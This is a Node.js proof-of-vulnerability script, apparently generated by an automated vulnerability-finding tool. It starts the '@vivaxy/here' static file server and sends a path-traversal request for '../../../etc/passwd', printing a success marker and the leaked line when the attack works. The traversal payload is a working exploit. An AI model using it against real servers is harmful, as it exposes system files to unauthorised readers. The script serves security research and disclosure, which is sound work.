// Deterministic PoV (PBT backend, http_server shape) for CWE-22.
// Starts the package server, replays the shrunk witness path over raw HTTP; no LLM.
// Run: node pov.js
const http = require('http'), net = require('net'), fs = require('fs'), os = require('os'), path = require('path');
// Mirror the harness: serve from a controlled root (mkdtemp/public) and chdir
// into it BEFORE require, so the shrunk witness path reproduces the same escape
// depth the generator found (avoids stage-A/stage-B cwd drift).
const _root = fs.mkdtempSync(path.join(os.tmpdir(), 'dt_pov_'));
const _safe = path.join(_root, 'public');
fs.mkdirSync(_safe);
fs.writeFileSync(path.join(_safe, 'index.html'), 'hello');
try { process.chdir(_safe); } catch (e) {}
let port = null;
const orig = net.Server.prototype.listen;
net.Server.prototype.listen = function (...a) {
  const ret = orig.apply(this, a);
  const ap = (typeof a[0] === 'number') ? a[0] : (a[0] && a[0].port);
  if (ap) port = ap;
  this.once('listening', () => { try { const ad = this.address(); if (ad && ad.port) port = ad.port; } catch (e) {} });
  return ret;
};
let mod; try { mod = require("@vivaxy/here"); } catch (e) {}
const start = {};
// Mirror the harness start logic so the witness reproduces (handler/factory/api
// modes + serve-root sentinel -> _safe). Keeps stage-A and this replay in sync.
const SERVE_ROOT = '__DELTATAINT_SERVE_ROOT__';
function _resolve(o) {
  if (!o || typeof o !== 'object') return (o === SERVE_ROOT ? _safe : o);
  const out = Array.isArray(o) ? [] : {};
  for (const k of Object.keys(o)) out[k] = _resolve(o[k]);
  return out;
}
const _opts = _resolve(start.options || {});
function _wrap(h) {
  net.Server.prototype.listen = orig;
  const srv = http.createServer((req, res) => { try { h(req, res); } catch (e) { try { res.statusCode = 500; res.end('e'); } catch (_) {} } });
  srv.listen(0, '127.0.0.1', () => { port = srv.address().port; });
}
if (start.mode === 'handler') {
  const h = start.handler ? (mod && mod[start.handler]) : (typeof mod === 'function' ? mod : null);
  if (typeof h === 'function') _wrap(h);
} else if (start.mode === 'factory') {
  const f = start.factoryExport ? (mod && mod[start.factoryExport]) : (typeof mod === 'function' ? mod : null);
  if (typeof f === 'function') { let p; try { p = f(_opts); } catch (e) {} if (typeof p === 'function') _wrap(p); }
} else if (start.mode === 'apply') {
  const fn = start.export ? (mod && mod[start.export]) : (typeof mod === 'function' ? mod : null);
  if (typeof fn === 'function' && Array.isArray(start.args)) {
    _wrap((req, res) => {
      const args = start.args.map(a => a === '__REQ__' ? req : a === '__RES__' ? res
                                     : a === SERVE_ROOT ? _safe : a);
      fn.apply(null, args);
    });
  }
} else if (start.api && mod && typeof mod[start.api] === 'function') { try { mod[start.api](_opts); } catch (e) {} }
else if (typeof mod === 'function') { try { mod(_opts); } catch (e) {} }
(async () => {
  for (let i = 0; i < 60 && !port; i++) await new Promise(r => setTimeout(r, 50));
  let body = "";
  if (port) {
    await new Promise(res => {
      const p = "../../../etc/passwd";
      const rq = http.get({ host: '127.0.0.1', port, path: (p.charAt(0) === '/' ? p : '/' + p) }, (resp) => {
        resp.on('data', b => { body += b; }); resp.on('end', res);
      });
      rq.on('error', res); setTimeout(res, 1500);
    });
  }
  if (body.indexOf("root:") !== -1) {
    // Print BOTH the marker AND the leaked line: the oracle greps for the
    // success marker AND the canonical file marker ('root:').
    console.log("DELTATAINT_TRIGGERED");
    console.log(String(body).split("\n")[0]);
  } else {
    console.log("no_trigger");
  }
  process.exit(0);
})();
